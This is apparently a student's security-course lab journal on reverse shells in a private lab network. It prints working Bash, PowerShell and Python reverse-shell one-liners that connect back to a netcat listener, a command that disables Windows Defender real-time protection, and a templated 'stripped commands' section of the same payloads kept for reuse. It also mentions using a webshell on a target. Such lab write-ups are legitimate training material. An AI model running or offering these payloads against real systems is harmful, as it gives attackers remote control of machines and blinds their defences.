In this lab we explored reverse shells and how to set them up/perform them in Bash, Command Prompt, and Python.

# Notes
First I logged into sec335-rocky(10.0.17.200), a generic Rocky Linux system meant for SEC-335 practic, with my cyber.local credentials. I then, on my kali box, setup a ```nc``` listener on port 4449/tcp with the command:
* ```nc -nlvp 4449```

```nc``` flags explained:
* -n = No DNS or service lookups
* -l = Listen for an incoming connection instead of beginning a connection one with a remote host
* -v = Verbose output
* -p = Specify source port to be used

Then on sec335-rocky, I used a native bash reverse shell to connect to the listener (command below):
* ```/bin/bash -i >& /dev/tcp/10.0.17.103/4449 0>&1```

With this, I could interact with sec335-rocky with my ```nc``` session!

I would then test this further by using the Weevely webshell I made in [Lab 8.1 - Weevely](https://github.com/Oliver-Mustoe/Oliver-Mustoe-Tech-Journal/wiki/Lab-8.1---Weevely) to execute the same process on the Pippin target (10.0.5.25). Below is a screenshot showing this process as well as showing I can execute commands on the target:  
![D2](https://user-images.githubusercontent.com/71083461/199617092-5831c045-64d4-4792-8f6a-1e6fe170514a.PNG)

Then I logged onto my Windows VM and turned off Windows Defender with the following command:
* ```Set-MpPreference -DisableRealtimeMonitoring $true```

Then, with a ```nc``` listener (same command as above) on my Kali VM, I could run the following code in Command Prompt on my Windows VM to have a powershell reverse shell in Kali (example of this in screenshot):
* ```powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.103',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"```  

![D3](https://user-images.githubusercontent.com/71083461/199618533-4570894c-d206-4ef7-acee-268aee7092cc.PNG)  

Finally, back on sec335-rocky, I ran the following Python command (with a ```nc``` listener on Kali) to get a Python reverse shell (modified version of [this script](https://github.com/ylevalle/python36shells/blob/master/reverse_shell.py) found on Github by user "ylevalle"):
* ```python3 -c "import sys, socket, os, pty;s=socket.socket(socket.AF_INET, socket.SOCK_STREAM);s.connect(('10.0.17.103',4449));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash');"```  

Screenshot of above Python reverse shell process:  
![D4](https://user-images.githubusercontent.com/71083461/199620056-58390901-c3b8-4b59-81c4-c2742bec8df0.PNG)  


## Stripped commands
Below is the commands for this lab stripped of IP's/ports for usage later:

#### nc listener
```bash
nc -nlvp {PORT}
```
#### Bash reverse shell
```bash
/bin/bash -i >& /dev/tcp/{IP_OF_LISTENER}/{PORT} 0>&1
```
#### Windows Powershell reverse shell
```cmd
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('{IP_OF_LISTENER}',{PORT}); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
#### Python reverse shell
(Modified from https://github.com/ylevalle/python36shells/blob/master/reverse_shell.py):
```python
python3 -c "import sys, socket, os, pty;s=socket.socket(socket.AF_INET, socket.SOCK_STREAM);s.connect(('{IP_OF_LISTENER}',{PORT}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash');"
```
# Reflection
* Make sure to know what interface (eth0, wg0) I should be targeting for that lab.
* Reverse shells are a powerful tool in a attackers toolbox. Once a initial foothold is gained, implementing one of the above reverse shells is game over for the defense.
* From our Wireshark captures in 8.1 and 8.2, monitoring traffic to see if there is any suspicious activity happening is vital. So with that in mind, I also want to explore and find a more encoded reverse shell (the same way that Weevely is a encoded webshell.)
# Sources
* https://www.windowscentral.com/how-manage-microsoft-defender-antivirus-powershell-windows-10
* https://github.com/ylevalle/python36shells/blob/master/reverse_shell.py
* https://blog.finxter.com/python-one-line-reverse-shell/ 
* https://linux.die.net/man/1/nc 